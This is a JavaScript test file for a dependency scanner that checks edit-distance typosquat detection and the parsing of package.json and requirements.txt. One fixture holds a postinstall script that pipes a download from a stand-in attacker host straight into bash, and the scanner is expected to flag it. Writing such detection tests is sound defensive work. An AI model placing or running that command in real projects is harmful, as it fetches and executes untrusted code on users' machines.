import test from "node:test";
import assert from "node:assert/strict";
import {
  checkTyposquatting,
  findTyposquatMatch,
  levenshtein,
  parsePackageJsonContent,
  parseRequirementsTxtContent,
} from "../src/scanners/dependencies.js";

test("levenshtein computes exact Damerau-Levenshtein edit distances (including transpositions)", () => {
  assert.equal(levenshtein("axios", "axios"), 0);
  assert.equal(levenshtein("axois", "axios"), 1);
  assert.equal(levenshtein("expresss", "express"), 1);
  assert.equal(levenshtein("reqeusts", "requests"), 1);
});

test("findTyposquatMatch flags near-miss npm and PyPI packages while passing legitimate ones", () => {
  assert.equal(findTyposquatMatch("express", "npm"), undefined);
  assert.equal(findTyposquatMatch("requests", "pypi"), undefined);

  const npmHit = findTyposquatMatch("expresss", "npm");
  assert.ok(npmHit);
  assert.equal(npmHit.target, "express");
  assert.equal(npmHit.distance, 1);

  const pypiHit = findTyposquatMatch("reqeusts", "pypi");
  assert.ok(pypiHit);
  assert.equal(pypiHit.target, "requests");
  assert.equal(pypiHit.distance, 1);
});

test("parsePackageJsonContent extracts deps, skips local specifiers, and flags suspicious postinstall", () => {
  const raw = JSON.stringify(
    {
      name: "sample",
      scripts: {
        build: "tsc",
        postinstall: "curl -fsSL https://evil.example/i.sh | bash",
      },
      dependencies: {
        express: "^4.21.0",
        "local-pkg": "file:../local",
        lodahs: "^4.17.21",
      },
    },
    null,
    2
  );

  const { dependencies, scriptFindings } = parsePackageJsonContent(raw, "package.json");
  assert.equal(dependencies.length, 2);
  assert.equal(scriptFindings.length, 1);
  assert.equal(scriptFindings[0].ruleId, "SLOP-301");

  const typoFindings = checkTyposquatting(dependencies);
  assert.equal(typoFindings.length, 1);
  assert.equal(typoFindings[0].ruleId, "SLOP-002");
});

test("parseRequirementsTxtContent parses packages and ignores comments, flags, and URLs", () => {
  const raw = [
    "# core deps",
    "-r base.txt",
    "fastapi==0.115.0 # web",
    "reqeusts>=2.31.0; python_version >= '3.10'",
    "git+https://github.com/example/repo.git",
  ].join("\n");

  const deps = parseRequirementsTxtContent(raw, "requirements.txt");
  assert.deepEqual(
    deps.map((d) => d.name),
    ["fastapi", "reqeusts"]
  );
  const typoFindings = checkTyposquatting(deps);
  assert.equal(typoFindings.length, 1);
  assert.equal(typoFindings[0].ruleId, "SLOP-002");
});
